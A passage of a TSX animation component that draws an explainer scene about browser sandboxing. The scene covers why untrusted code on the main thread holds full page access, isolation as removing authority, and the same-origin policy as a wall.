              <StorageIcon key={k} cx={px} cy={py - 22} s={40} opacity={op} />
            );
          })}
        </g>
      )}
      {n(scene.stamp) > 0.01 && (
        <g
          opacity={Math.min(1, n(scene.stamp))}
          transform={`translate(${BIG.x + 320} ${BIG.y + BIG_H + 14}) rotate(-5) scale(${lerp(1.7, 1, Math.min(1, n(scene.stamp)))})`}
        >
          <rect x={-215} y={-36} width={430} height={72} rx={10} fill={HALO_FILL} fillOpacity={0.88} stroke={SNIP_LIT} strokeWidth={5} />
          <text y={12} fontSize={34} fontWeight={800} fill={SNIP_LIT} textAnchor="middle" fontFamily="-apple-system, Helvetica, Arial, sans-serif" letterSpacing={1}>
            ordinary browser calls
          </text>
        </g>
      )}

      {/* line 3: the door on the tab's left edge */}
      {n(scene.door) > 0.01 && (
        <g opacity={n(scene.door) * (1 - endFade)}>
          <Glow x={DOOR.x} y={(DOOR.y0 + DOOR.y1) / 2} r={120} color="#ffd9ee" opacity={0.7 + 0.3 * Math.sin(drift * 2)} />
          <rect x={DOOR.x - 9} y={DOOR.y0} width={18} height={DOOR.y1 - DOOR.y0} rx={6} fill="#ffe6f3" opacity={0.85} />
          <rect x={DOOR.x - 16} y={DOOR.y0 - 8} width={32} height={10} rx={4} fill={border} />
          <rect x={DOOR.x - 16} y={DOOR.y1 - 2} width={32} height={10} rx={4} fill={border} />
          <Txt x={170} y={196} size={24} mono color={INK} weight={600}>
            createContainer()
          </Txt>
          <Txt x={170} y={228} size={24} mono color={INK} weight={600}>
            .execute(code)
          </Txt>
        </g>
      )}
      <g opacity={n(scene.noSetup)}>
        <Txt x={170} y={400} size={30} color={INK}>
          no setup
        </Txt>
      </g>
      <Txt x={SNIP_C.x} y={HOME.y + SMALL_H + 38} size={24} color={INK} opacity={n(scene.mainLabel)}>
        main thread · your page
      </Txt>
      <Tag x={170} y={276} text="danger, on purpose" color={SNIP_LIT} size={22} opacity={n(scene.danger) * (1 - endFade)} />

      {/* line 5: the README plaque */}
      {plaque > 0.01 && plq < 0.99 && (
        <g opacity={Math.min(1, plaque) * (1 - plq)} transform={`translate(${plaqueX} 318) rotate(${-2 * (1 - plq)}) scale(${lerp(1.5, 1, Math.min(1, plaque))})`}>
          <rect x={-283} y={-176} width={566} height={352} rx={18} fill="#160b0d" fillOpacity={0.96} stroke={SNIP_LIT} strokeWidth={6} />
          <rect x={-271} y={-164} width={542} height={328} rx={12} fill="none" stroke={SNIP_LIT} strokeOpacity={0.35} strokeWidth={2} />
          <path d="M -212 -128 l 22 -38 l 22 38 z" fill="none" stroke={SNIP_LIT} strokeWidth={4} strokeLinejoin="round" />
          <text x={-190} y={-133} fontSize={22} fontWeight={800} fill={SNIP_LIT} textAnchor="middle">
            !
          </text>
          <text x={-150} y={-128} fontSize={34} fontWeight={800} fill={SNIP_LIT} fontFamily="-apple-system, Helvetica, Arial, sans-serif">
            README warning
          </text>
          <text x={-240} y={-40} fontSize={31} fontWeight={700} fill="#f4e7e7" fontFamily="-apple-system, Helvetica, Arial, sans-serif">
            with untrusted code: never
          </text>
          <line x1={-240} x2={-240 + 412 * n(scene.ul1)} y1={-24} y2={-24} stroke={SNIP_LIT} strokeWidth={5} strokeLinecap="round" />
          <g opacity={n(scene.plq2)}>
          <text x={-240} y={52} fontSize={31} fontWeight={700} fill="#f4e7e7" fontFamily="-apple-system, Helvetica, Arial, sans-serif">
            main thread: full access
          </text>
          <text x={-240} y={94} fontSize={31} fontWeight={700} fill="#f4e7e7" fontFamily="-apple-system, Helvetica, Arial, sans-serif">
            to your page
          </text>
          <line
            x1={-240}
            x2={-240 + 380 * clamp(n(scene.ul2) * 1.6)}
            y1={66}
            y2={66}
            stroke={SNIP_LIT}
            strokeWidth={5}
            strokeLinecap="round"
          />
          <line x1={-240} x2={-240 + 190 * clamp(n(scene.ul2) * 1.6 - 0.6)} y1={108} y2={108} stroke={SNIP_LIT} strokeWidth={5} strokeLinecap="round" />
          </g>
        </g>
      )}

      {/* line 6: their interests, your authority */}
      <Txt x={shX(SNIP_C.x)} y={shY(TAB_B) + 40} size={30} color={SNIP_LIT} opacity={n(scene.their) * (1 - l6Fade)}>
        their interests
      </Txt>
      {authority > 0.01 && (
        <g opacity={1 - l6Fade}>
          <path
            d="M 792 146 q 16 0 16 16 L 808 290 q 0 16 16 16 q -16 0 -16 16 L 808 452 q 0 16 -16 16"
            fill="none"
            stroke={TAB_TEXT}
            strokeWidth={4}
            strokeLinecap="round"
            strokeLinejoin="round"
            strokeDasharray={`${700 * authority} 1400`}
          />
          <Txt x={842} y={316} size={36} color={TAB_TEXT} weight={700} anchor="start" opacity={clamp(authority * 2)}>
            your authority
          </Txt>
          <Txt x={842} y={378} size={28} color={INK} weight={600} anchor="start" opacity={isoLabel}>
            isolation =
          </Txt>
          <Txt x={842} y={414} size={28} color={INK} weight={600} anchor="start" opacity={isoLabel}>
            subtracting authority
          </Txt>
        </g>
      )}

      {/* line 7: the wall rises beside the grey tab */}
      <Wall x={WALL_X} y0={100} y1={560} grow={n(scene.wall)} hatch={0} />
      <g opacity={n(scene.wallLabel)}>
        <Txt x={WALL_X + 34} y={262} size={36} anchor="start" weight={700}>
          same-origin
        </Txt>
        <Txt x={WALL_X + 34} y={304} size={36} anchor="start" weight={700}>
          policy
        </Txt>
        <Txt x={WALL_X + 34} y={346} size={28} anchor="start" color={DIM} weight={600}>
          since 1995
        </Txt>
      </g>
      <g opacity={n(scene.next)}>
        <Txt x={WALL_X + 34} y={432} size={24} anchor="start" color={DIM} weight={500}>
          next:
        </Txt>
        <Txt x={WALL_X + 34} y={464} size={26} anchor="start" color={INK} weight={600}>
          the browser's own wall
        </Txt>
      </g>
    </Camera>
  );
}

const HALO_FILL = '#120a0c';

/** a point on the dashed path from the snippet's fetch to the stranger's server */
function LEAK_AT(u: number): [number, number] {
  const p0 = [BIG.x + 545, BIG.y + BIG_H - 60];
  const p1 = [BIG.x + 640, BIG.y + BIG_H + 40];
  const p2 = [BIG.x + 560, BIG.y + BIG_H + 95];
  const p3 = [168, BIG.y + BIG_H + 85];
  const v = 1 - u;
  const f = (k: number) => v * v * v * p0[k] + 3 * v * v * u * p1[k] + 3 * v * u * u * p2[k] + u * u * u * p3[k];
  return [f(0), f(1)];
}

export const vizScene = () => scene;
